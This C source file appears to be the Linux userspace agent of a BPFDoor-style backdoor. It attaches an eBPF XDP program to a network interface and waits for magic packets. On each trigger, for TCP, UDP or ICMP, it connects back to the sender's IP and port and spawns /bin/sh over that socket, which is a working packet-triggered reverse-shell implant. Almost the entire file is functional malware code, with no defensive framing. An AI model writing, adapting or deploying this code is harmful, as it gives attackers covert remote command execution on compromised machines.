// SPDX-License-Identifier: MIT
/**
 * bpfdoor_linux.c  –  Linux userspace agent for BPFDoor
 *
 * Loads out/bpfdoor_ebpf_windows.o (a standard eBPF ELF, compiled by the
 * Windows-target Clang toolchain but containing portable eBPF bytecode),
 * attaches it as an XDP program on the requested network interface, then
 * polls the bpfdoor_events ring-buffer for magic-packet hits.
 *
 * On a hit it does the same thing the Windows version does:
 *   TCP event  -> connect back to src_ip:port, send "3458", exec /bin/sh
 *   UDP/ICMP   -> connect back to src_ip:port,               exec /bin/sh
 *
 * Usage:
 *   sudo ./out/bpfdoor_linux [interface]   (default: eth0)
 *
 * Build:
 *   gcc -Wall -O2 -o out/bpfdoor_linux bpfdoor_linux.c -lbpf
 *
 * NOTE on XDP action constants:
 *   The .o was built against the eBPF-for-Windows SDK where XDP_PASS=1 and
 *   XDP_DROP=2.  On mainline Linux XDP_PASS=2, XDP_DROP=1.  The verifier
 *   accepts both values as valid return codes (they are just integers), so the
 *   program loads and runs; "drop" packets will instead be passed and vice
 *   versa if the Windows-built blob is used verbatim.  If you want correct
 *   semantics on Linux, recompile bpfdoor_ebpf.c for the linux target
 *   (make build-ebpf) and point BPF_OBJ at out/bpfdoor_ebpf.o.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <signal.h>
#include <unistd.h>
#include <stdint.h>

#include <arpa/inet.h>
#include <sys/socket.h>
#include <net/if.h>

#include <bpf/libbpf.h>
#include <bpf/bpf.h>

/* ---- tunables ----------------------------------------------------------- */
#define BPF_OBJ     "out/bpfdoor_ebpf_windows.o"
#define PROG_NAME   "bpfdoor_filter_xdp"
#define MAP_NAME    "bpfdoor_events"
#define DEFAULT_IF  "eth0"
#define POLL_MS     100

/* ---- event struct (must match bpfdoor_ebpf.c) --------------------------- */
struct magic_event {
    uint32_t src_ip;
    uint8_t  protocol;
    uint16_t port;
} __attribute__((packed));

/* ---- globals for signal handler ----------------------------------------- */
static volatile int running = 1;
static void sig_handler(int sig) { (void)sig; running = 0; }

/* ---- shell helpers ------------------------------------------------------- */

/**
 * try_link – connect a TCP socket back to ip:port.
 * Returns connected fd on success, -1 on failure.
 */
static int try_link(uint32_t ip, uint16_t port)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port   = htons(port),
        .sin_addr   = { .s_addr = ip },
    };

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

/**
 * spawn_shell – dup2 the connected socket onto stdin/stdout/stderr then
 * exec /bin/sh.  Called in a child process (fork).
 */
static void spawn_shell(int sock_fd)
{
    dup2(sock_fd, STDIN_FILENO);
    dup2(sock_fd, STDOUT_FILENO);
    dup2(sock_fd, STDERR_FILENO);
    close(sock_fd);

    char *argv[] = { "/bin/sh", NULL };
    execve("/bin/sh", argv, NULL);
    /* execve only returns on error */
    _exit(1);
}

/**
 * getshell – mirror of the Windows version:
 *   connect back, send "3458" magic string, exec shell.
 */
static void getshell(uint32_t ip, uint16_t port)
{
    char ip_str[INET_ADDRSTRLEN];
    struct in_addr ia = { .s_addr = ip };
    inet_ntop(AF_INET, &ia, ip_str, sizeof(ip_str));
    printf("[DEBUG] Attempting reverse shell back to %s:%u\n", ip_str, port);

    int sock = try_link(ip, port);
    if (sock < 0) {
        printf("[DEBUG] Failed to connect back for shell.\n");
        return;
    }

    printf("[DEBUG] Connected. Sending magic string and spawning shell...\n");
    send(sock, "3458", 4, 0);

    pid_t pid = fork();
    if (pid == 0) {
        spawn_shell(sock);   /* child */
    } else if (pid > 0) {
        close(sock);         /* parent doesn't wait – fire and forget */
    } else {
        perror("fork");
        close(sock);
    }
}

/* ---- ring-buffer callback ------------------------------------------------ */
static int handle_event(void *ctx, void *data, size_t data_sz)
{
    (void)ctx;
    if (data_sz < sizeof(struct magic_event)) return 0;

    struct magic_event *e = (struct magic_event *)data;

    char ip_str[INET_ADDRSTRLEN];
    struct in_addr ia = { .s_addr = e->src_ip };
    inet_ntop(AF_INET, &ia, ip_str, sizeof(ip_str));

    printf("[DEBUG] Received magic event!  protocol=%u  src=%s  port=%u\n",
           e->protocol, ip_str, e->port);

    if (e->protocol == 6) {          /* TCP */
        printf("[DEBUG] TCP event -> reverse shell\n");
        getshell(e->src_ip, e->port);
    } else {                         /* UDP / ICMP */
        printf("[DEBUG] UDP/ICMP event -> reverse shell\n");
        int sock = try_link(e->src_ip, e->port);
        if (sock >= 0) {
            printf("[DEBUG] Connected. Spawning shell...\n");
            pid_t pid = fork();
            if (pid == 0) {
                spawn_shell(sock);
            } else if (pid > 0) {
                close(sock);
            } else {
                perror("fork");
                close(sock);
            }
        } else {
            printf("[DEBUG] Failed to connect back.\n");
        }
    }
    return 0;
}

/* ---- libbpf log suppressor (optional: remove for verbose output) --------- */
static int libbpf_print_fn(enum libbpf_print_level level,
                            const char *fmt, va_list args)
{
    if (level == LIBBPF_DEBUG) return 0;   /* silence debug spam */
    return vfprintf(stderr, fmt, args);
}

/* ---- main ---------------------------------------------------------------- */
int main(int argc, char *argv[])
{
    const char *ifname = (argc > 1) ? argv[1] : DEFAULT_IF;

    printf("[DEBUG] Starting BPFDoor Linux Userspace Agent...\n");
    printf("[DEBUG] Interface: %s\n", ifname);
    printf("[DEBUG] eBPF object: %s\n", BPF_OBJ);

    /* Resolve interface index */
    unsigned int ifindex = if_nametoindex(ifname);
    if (ifindex == 0) {
        fprintf(stderr, "[ERROR] Interface '%s' not found: %s\n",
                ifname, strerror(errno));
        return 1;
    }
    printf("[DEBUG] Interface index: %u\n", ifindex);

    /* Install libbpf print callback */
    libbpf_set_print(libbpf_print_fn);

    /* ---- 1. Open the eBPF object ---------------------------------------- */
    printf("[DEBUG] Opening eBPF object: %s\n", BPF_OBJ);
    struct bpf_object *obj = bpf_object__open_file(BPF_OBJ, NULL);
    if (libbpf_get_error(obj)) {
        fprintf(stderr, "[ERROR] Failed to open eBPF object '%s'.\n", BPF_OBJ);
        return 1;
    }

    /* ---- 2. Find the XDP program and set its type ----------------------- */
    struct bpf_program *prog =
        bpf_object__find_program_by_name(obj, PROG_NAME);
    if (!prog) {
        fprintf(stderr, "[ERROR] Program '%s' not found in object.\n", PROG_NAME);
        bpf_object__close(obj);
        return 1;
    }

    printf("[DEBUG] Setting program type to XDP...\n");
    bpf_program__set_type(prog, BPF_PROG_TYPE_XDP);

    /* ---- 3. Load (verify + pin into kernel) ----------------------------- */
    printf("[DEBUG] Loading eBPF object into kernel...\n");
    int err = bpf_object__load(obj);
    if (err) {
        fprintf(stderr, "[ERROR] bpf_object__load failed: %d (%s)\n",
                err, strerror(-err));
        bpf_object__close(obj);
        return 1;
    }

    /* ---- 4. Attach XDP to the interface --------------------------------- */
    printf("[DEBUG] Attaching XDP program to interface index %u...\n", ifindex);
    struct bpf_link *link = bpf_program__attach_xdp(prog, (int)ifindex);
    if (libbpf_get_error(link)) {
        fprintf(stderr, "[ERROR] Failed to attach XDP to interface %u: %ld\n",
                ifindex, libbpf_get_error(link));
        bpf_object__close(obj);
        return 1;
    }
    printf("[DEBUG] XDP program attached successfully.\n");

    /* ---- 5. Find the ring-buffer map ------------------------------------ */
    struct bpf_map *events_map =
        bpf_object__find_map_by_name(obj, MAP_NAME);
    if (!events_map) {
        fprintf(stderr, "[ERROR] Map '%s' not found.\n", MAP_NAME);
        bpf_link__destroy(link);
        bpf_object__close(obj);
        return 1;
    }

    /* ---- 6. Create ring buffer ------------------------------------------ */
    printf("[DEBUG] Creating ring buffer...\n");
    struct ring_buffer *rb =
        ring_buffer__new(bpf_map__fd(events_map), handle_event, NULL, NULL);
    if (!rb) {
        fprintf(stderr, "[ERROR] ring_buffer__new failed.\n");
        bpf_link__destroy(link);
        bpf_object__close(obj);
        return 1;
    }

    /* ---- 7. Poll loop --------------------------------------------------- */
    signal(SIGINT,  sig_handler);
    signal(SIGTERM, sig_handler);

    printf("[DEBUG] Entering polling loop (Ctrl-C to stop)...\n");
    int total_events = 0, poll_count = 0;

    while (running) {
        err = ring_buffer__poll(rb, POLL_MS);
        if (err > 0) {
            total_events += err;
            printf("[DEBUG] Polled %d event(s) (total: %d)\n", err, total_events);
        } else if (err == -EINTR) {
            break;
        } else if (err < 0) {
            fprintf(stderr, "[ERROR] ring_buffer__poll: %d\n", err);
            break;
        }

        if (++poll_count % 100 == 0)
            printf("[DEBUG] Still polling... (total events: %d)\n", total_events);
    }

    /* ---- 8. Cleanup ----------------------------------------------------- */
    printf("[DEBUG] Cleaning up...\n");
    ring_buffer__free(rb);
    bpf_link__destroy(link);
    bpf_object__close(obj);

    return 0;
}
